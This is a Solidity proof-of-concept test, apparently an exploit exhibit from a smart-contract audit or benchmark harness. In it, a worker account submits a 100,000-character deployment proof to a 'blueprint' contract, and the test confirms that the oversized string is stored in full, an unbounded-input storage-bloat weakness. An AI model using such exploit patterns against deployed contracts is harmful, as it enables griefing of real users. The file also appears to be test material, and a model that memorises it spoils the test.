// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_196_L02_r1 is ExhibitHarness {
    address constant WORKER = address(0x1234);
    address constant USER = address(0xBEEF);

    function _createHugeString(uint256 len) internal pure returns (string memory) {
        bytes memory b = new bytes(len);
        for (uint256 i = 0; i < len; i++) {
            b[i] = "A";
        }
        return string(b);
    }

    function _setupAndClaim() internal returns (bytes32 pid, bytes32 rid) {
        pid = keccak256("project_bloat_l02");
        string memory proposal = "proposal";
        string memory serverURL = "https://example.com";
        vm.prank(USER);
        rid = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, serverURL);
        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(pid, rid);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(WORKER);

        (bytes32 pid, bytes32 rid) = _setupAndClaim();

        uint256 hugeLen = 100000;
        string memory hugeProof = _createHugeString(hugeLen);

        vm.prank(WORKER);
        blueprint.submitProofOfDeployment(pid, rid, hugeProof);

        string memory stored = blueprint.getDeploymentProof(rid);
        assertEq(stored.length, hugeLen, "proof not stored fully");
    }
}
